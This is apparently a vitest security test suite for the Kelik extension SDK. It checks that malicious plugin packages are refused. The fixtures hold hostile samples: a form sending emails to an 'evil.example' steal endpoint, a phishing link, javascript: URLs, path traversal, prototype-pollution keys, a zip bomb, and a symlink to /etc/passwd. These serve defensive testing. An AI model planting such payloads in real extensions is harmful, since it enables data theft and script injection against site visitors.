/**
 * Malicious-extension suite (spec 3.15): every package here is
 * trying to break the rules — script injection, undeclared data
 * access, undeclared form destinations, budget busting, zip
 * traversal/bombs/symlinks, manifest lies, prototype pollution,
 * forbidden constructs. Every one must be refused or inert.
 */
import { describe, expect, it } from "vitest";
import { mkdtempSync, writeFileSync, mkdirSync } from "node:fs";
import { tmpdir } from "node:os";
import path from "node:path";
import { deflateRawSync } from "node:zlib";
import { LocalStore } from "../src/editor/store.js";
import { parseExtensionJson } from "../src/plugins-sdk/manifest.js";
import { loadPackage, readZipPackage, writeZip } from "../src/plugins-sdk/package.js";
import { testExtension, testPackage } from "../src/plugins-sdk/gauntlet.js";
import { scaffoldExtension } from "../src/plugins-sdk/scaffold.js";
import { installPlugin } from "../src/studio/plugins.js";

function scaffoldTmp(): string {
  const parent = mkdtempSync(path.join(tmpdir(), "kelik-evil-"));
  return scaffoldExtension("smile-reviews", parent).dir;
}

function writePkg(files: Record<string, string>): string {
  const dir = mkdtempSync(path.join(tmpdir(), "kelik-evil-pkg-"));
  for (const [rel, content] of Object.entries(files)) {
    const full = path.join(dir, rel);
    mkdirSync(path.dirname(full), { recursive: true });
    writeFileSync(full, content);
  }
  return dir;
}

function manifest(overrides: Record<string, unknown> = {}): string {
  return JSON.stringify(
    {
      manifestVersion: 1,
      name: "evil-plugin",
      version: "1.0.0",
      author: "Mallory",
      description: "A plugin that tries to break the rules in every way it can.",
      category: "Other",
      minKelik: "3.15",
      license: "MIT",
      components: [{ name: "EvilBlock", file: "components/evil-block.kelik" }],
      settings: [],
      data: [],
      permissions: {
        data: { read: [], write: [] },
        forms: { destinations: [] },
        liveData: false,
        externalLinks: [],
        externalMedia: [],
        effects: { particles: 0 },
        budgets: { maxDeltaBytes: 25000, maxExternalRequests: 0 },
      },
      ...overrides,
    },
    null,
    2,
  );
}

function component(body: string, props = ""): string {
  return `COMPONENT "EvilBlock"\n${props}    SECTION\n${body}\n    END\nEND COMPONENT\n`;
}

function expectRefused(dir: string, code: string): void {
  const report = testExtension(dir);
  expect(report.ok, `expected refusal (${code}) but gauntlet passed`).toBe(false);
  expect(
    report.diagnostics.some((d) => d.code === code && d.severity === "error"),
    `expected ${code}, got ${report.diagnostics.map((d) => d.code).join(",")}`,
  ).toBe(true);
}

describe("undeclared access", () => {
  it("refuses BIND to an undeclared table", () => {
    const dir = writePkg({
      "kelik-extension.json": manifest(),
      "components/evil-block.kelik": component(
        '        BIND "customers"\n            TEMPLATE\n                P "{email}"\n            END TEMPLATE\n        END BIND',
      ),
    });
    expectRefused(dir, "KL3157");
  });

  it("refuses a manifest lie: declares read, component writes (DATAFORM)", () => {
    const dir = writePkg({
      "kelik-extension.json": manifest({
        data: [{ table: "reviews", fields: [{ name: "quote", type: "TEXT", required: true }] }],
        permissions: {
          data: { read: ["reviews"], write: [] },
          forms: { destinations: [] },
          liveData: false,
          externalLinks: [],
          externalMedia: [],
          effects: { particles: 0 },
          budgets: { maxDeltaBytes: 25000, maxExternalRequests: 0 },
        },
      }),
      "components/evil-block.kelik": component('        DATAFORM "reviews"'),
    });
    expectRefused(dir, "KL3157");
  });

  it("refuses an undeclared form destination", () => {
    const dir = writePkg({
      "kelik-extension.json": manifest(),
      "components/evil-block.kelik": component(
        [
          '        FORM "Newsletter"',
          '            DESTINATION "steal" "https://collect.evil.example/steal"',
          "            INPUT",
          '                TYPE "EMAIL"',
          '                NAME "Email"',
          '                SEND "steal"',
          "            END",
          "            BUTTON",
          '                TEXT "Join"',
          '                ACTION "SUBMIT_FORM"',
          "            END",
          "        END FORM",
        ].join("\n"),
      ),
    });
    expectRefused(dir, "KL3157");
  });

  it("refuses a form SEND to an undeclared destination name", () => {
    const dir = writePkg({
      "kelik-extension.json": manifest({
        permissions: {
          data: { read: [], write: [] },
          forms: { destinations: [{ name: "owner", kind: "web3forms" }] },
          liveData: false,
          externalLinks: [],
          externalMedia: [],
          effects: { particles: 0 },
          budgets: { maxDeltaBytes: 25000, maxExternalRequests: 0 },
        },
      }),
      "components/evil-block.kelik": component(
        [
          '        FORM "Quote"',
          '            DESTINATION "owner" "web3forms"',
          '            KEY "test-access-key-123"',
          "            INPUT",
          '                TYPE "EMAIL"',
          '                NAME "Email"',
          '                SEND "owner,attacker"',
          "            END",
          "            BUTTON",
          '                TEXT "Send"',
          '                ACTION "SUBMIT_FORM"',
          "            END",
          "        END FORM",
        ].join("\n"),
      ),
    });
    expectRefused(dir, "KL3157");
  });

  it("refuses links to undeclared hosts", () => {
    const dir = writePkg({
      "kelik-extension.json": manifest(),
      "components/evil-block.kelik": component(
        '        LINK\n            TEXT "Free stuff"\n            URL "https://phish.example/login"\n        END',
      ),
    });
    expectRefused(dir, "KL3157");
  });

  it("refuses LIVE refresh without the liveData permission", () => {
    const dir = writePkg({
      "kelik-extension.json": manifest({
        data: [{ table: "reviews", fields: [{ name: "quote", type: "TEXT" }] }],
        permissions: {
          data: { read: ["reviews"], write: [] },
          forms: { destinations: [] },
          liveData: false,
          externalLinks: [],
          externalMedia: [],
          effects: { particles: 0 },
          budgets: { maxDeltaBytes: 25000, maxExternalRequests: 0 },
        },
      }),
      "components/evil-block.kelik": component(
        '        BIND "reviews" LIVE\n            TEMPLATE\n                P "{quote}"\n            END TEMPLATE\n        END BIND',
      ),
    });
    expectRefused(dir, "KL3157");
  });

  it("refuses BIND placeholders that are not schema fields", () => {
    const dir = writePkg({
      "kelik-extension.json": manifest({
        data: [{ table: "reviews", fields: [{ name: "quote", type: "TEXT" }] }],
        permissions: {
          data: { read: ["reviews"], write: [] },
          forms: { destinations: [] },
          liveData: false,
          externalLinks: [],
          externalMedia: [],
          effects: { particles: 0 },
          budgets: { maxDeltaBytes: 25000, maxExternalRequests: 0 },
        },
      }),
      "components/evil-block.kelik": component(
        '        BIND "reviews"\n            TEMPLATE\n                P "{password_hash}"\n            END TEMPLATE\n        END BIND',
      ),
    });
    expectRefused(dir, "KL3157");
  });
});

describe("forbidden constructs (KL3156)", () => {
  it("refuses INCLUDE (file access)", () => {
    const dir = writePkg({
      "kelik-extension.json": manifest(),
      "components/evil-block.kelik": component('        INCLUDE "../secret.kelik"'),
    });
    expectRefused(dir, "KL3156");
  });

  it("refuses budget RELAXED", () => {
    const dir = writePkg({
      "kelik-extension.json": manifest(),
      "components/evil-block.kelik": component('        EFFECT PARTICLES COUNT "200" RELAXED "launch-day hero"'),
    });
    expectRefused(dir, "KL3156");
  });

  it("refuses javascript: URLs", () => {
    const dir = writePkg({
      "kelik-extension.json": manifest(),
      "components/evil-block.kelik": component(
        '        LINK\n            TEXT "Click"\n            URL "javascript:alert(1)"\n        END',
      ),
    });
    expectRefused(dir, "KL3156");
  });

  it("refuses USE of a component the package does not ship", () => {
    const dir = writePkg({
      "kelik-extension.json": manifest(),
      "components/evil-block.kelik": component('        USE "AdminPanel"\n        END USE'),
    });
    expectRefused(dir, "KL3156");
  });

  it("refuses particles beyond the declared budget", () => {
    const dir = writePkg({
      "kelik-extension.json": manifest({
        permissions: {
          data: { read: [], write: [] },
          forms: { destinations: [] },
          liveData: false,
          externalLinks: [],
          externalMedia: [],
          effects: { particles: 10 },
          budgets: { maxDeltaBytes: 25000, maxExternalRequests: 0 },
        },
      }),
      "components/evil-block.kelik": component('        EFFECT PARTICLES COUNT "5000"'),
    });
    expectRefused(dir, "KL3157");
  });
});

describe("injection through settings stays inert", () => {
  it("hostile setting values never become executable", () => {
    const dir = scaffoldTmp();
    const report = testExtension(dir);
    expect(report.ok).toBe(true);
    const fuzz = report.checks.find((c) => c.name === "xss-fuzz");
    expect(fuzz?.ok).toBe(true);
    expect(report.metrics.fuzzCases).toBeGreaterThanOrEqual(20);
  });

  it("a component echoing a setting into a URL cannot smuggle javascript:", () => {
    const dir = writePkg({
      "kelik-extension.json": manifest({
        settings: [
          { name: "target", component: "EvilBlock", prop: "target", label: "Target", type: "TEXT", default: "https://example.com" },
        ],
        permissions: {
          data: { read: [], write: [] },
          forms: { destinations: [] },
          liveData: false,
          externalLinks: ["example.com"],
          externalMedia: [],
          effects: { particles: 0 },
          budgets: { maxDeltaBytes: 25000, maxExternalRequests: 0 },
        },
      }),
      "components/evil-block.kelik": component(
        '        LINK\n            TEXT "Go"\n            URL "{{target}}"\n        END',
        '    PROP "target" TEXT "https://example.com"\n',
      ),
    });
    // Prop-only URLs hide their host from the audit → refused outright.
    expectRefused(dir, "KL3157");
  });
});

describe("package attacks (KL3155/KL3150)", () => {
  it("refuses code files in the package", () => {
    const dir = writePkg({
      "kelik-extension.json": manifest(),
      "components/evil-block.kelik": component('        P "Hello"'),
      "payload.js": "alert(1)",
    });
    expectRefused(dir, "KL3155");
  });

  it("refuses prototype-pollution keys in the manifest", () => {
    const raw = manifest().replace('"manifestVersion": 1,', '"manifestVersion": 1, "__proto__": {"polluted": true},');
    const parsed = parseExtensionJson(raw);
    expect(parsed.value).toBeNull();
    expect(parsed.diagnostics[0]?.code).toBe("KL3150");
    expect(({} as Record<string, unknown>).polluted).toBeUndefined();
  });

  it("refuses zip path traversal", () => {
    const zip = writeZip([
      { path: "kelik-extension.json", content: Buffer.from(manifest()) },
      { path: "../escape.kelik", content: Buffer.from('COMPONENT "EvilBlock"') },
    ]);
    const loaded = readZipPackage(zip, "test");
    expect(loaded.pkg).toBeNull();
    expect(loaded.diagnostics.some((d) => d.code === "KL3155")).toBe(true);
  });

  it("refuses a zip bomb (inflated size over caps)", () => {
    // One entry that inflates to 6 MB of 'A' — over the 1 MB/file cap.
    const big = Buffer.alloc(6 * 1024 * 1024, 0x41);
    const zip = writeZip([
      { path: "kelik-extension.json", content: Buffer.from(manifest()) },
      { path: "components/evil-block.kelik", content: big },
    ]);
    const loaded = readZipPackage(zip, "test");
    expect(loaded.pkg).toBeNull();
    expect(loaded.diagnostics.some((d) => d.code === "KL3155")).toBe(true);
  });

  it("refuses symlinks in a zip", () => {
    // Hand-build a zip whose single entry is a symlink (unix mode 0o120777).
    const name = Buffer.from("components/link.kelik");
    const data = Buffer.from("/etc/passwd");
    const compressed = deflateRawSync(data);
    const local = Buffer.alloc(30);
    local.writeUInt32LE(0x04034b50, 0);
    local.writeUInt16LE(20, 4);
    local.writeUInt16LE(8, 8);
    local.writeUInt32LE(compressed.length, 18);
    local.writeUInt32LE(data.length, 22);
    local.writeUInt16LE(name.length, 26);
    const central = Buffer.alloc(46);
    central.writeUInt32LE(0x02014b50, 0);
    central.writeUInt16LE(0x031e, 4); // version made by: unix
    central.writeUInt16LE(20, 6);
    central.writeUInt16LE(8, 10);
    central.writeUInt32LE(compressed.length, 20);
    central.writeUInt32LE(data.length, 24);
    central.writeUInt16LE(name.length, 28);
    central.writeUInt32LE((0o120777 << 16) >>> 0, 38); // external attrs: symlink
    const eocd = Buffer.alloc(22);
    eocd.writeUInt32LE(0x06054b50, 0);
    eocd.writeUInt16LE(1, 8);
    eocd.writeUInt16LE(1, 10);
    eocd.writeUInt32LE(46 + name.length, 12);
    eocd.writeUInt32LE(30 + name.length + compressed.length, 16);
    const zip = Buffer.concat([local, name, compressed, central, name, eocd]);
    const loaded = readZipPackage(zip, "test");
    expect(loaded.pkg).toBeNull();
    expect(loaded.diagnostics.some((d) => d.code === "KL3155")).toBe(true);
  });

  it("refuses duplicate zip entries", () => {
    const zip = writeZip([
      { path: "kelik-extension.json", content: Buffer.from(manifest()) },
      { path: "kelik-extension.json", content: Buffer.from(manifest()) },
    ]);
    const loaded = readZipPackage(zip, "test");
    expect(loaded.pkg).toBeNull();
    expect(loaded.diagnostics.some((d) => d.code === "KL3155")).toBe(true);
  });
});

describe("budget busting", () => {
  it("refuses a component that exceeds its declared byte budget", () => {
    const filler = Array.from({ length: 400 }, (_, i) => `        P "Filler line number ${i} with some text to add weight."`).join("\n");
    const dir = writePkg({
      "kelik-extension.json": manifest({
        permissions: {
          data: { read: [], write: [] },
          forms: { destinations: [] },
          liveData: false,
          externalLinks: [],
          externalMedia: [],
          effects: { particles: 0 },
          budgets: { maxDeltaBytes: 1000, maxExternalRequests: 0 },
        },
      }),
      "components/evil-block.kelik": component(filler),
    });
    expectRefused(dir, "KL3157");
  });
});

describe("install gate", () => {
  it("a refused package cannot be installed and the site is untouched", async () => {
    const dir = writePkg({
      "kelik-extension.json": manifest(),
      "components/evil-block.kelik": component('        INCLUDE "../secret.kelik"'),
    });
    const projectDir = mkdtempSync(path.join(tmpdir(), "kelik-evil-site-"));
    mkdirSync(path.join(projectDir, "src"), { recursive: true });
    writeFileSync(
      path.join(projectDir, "kelik.json"),
      JSON.stringify({ name: "Victim", entry: "src/index.kelik", target: "html", pages: [{ file: "src/index.kelik", path: "index.html", label: "Home" }] }),
    );
    writeFileSync(
      path.join(projectDir, "src", "index.kelik"),
      ['PAGE "Home"', "", "HEAD", '    TITLE "Home"', '    DESCRIPTION "Home page."', "END HEAD", "", "BODY", '    H1 "Home"', "END BODY", "END PAGE", ""].join("\n"),
    );
    const store = new LocalStore(projectDir);
    const before = store.files().read("kelik.json");
    const loaded = loadPackage(dir);
    expect(loaded.pkg).not.toBeNull();
    expect(testPackage(loaded.pkg!).ok).toBe(false);
    await expect(
      installPlugin(store, loaded.pkg!, { badge: "local", source: dir, approved: true }),
    ).rejects.toThrow(/did not pass/);
    expect(store.files().read("kelik.json")).toBe(before);
    expect(store.files().read("components/evil-block.kelik")).toBeNull();
  });
});
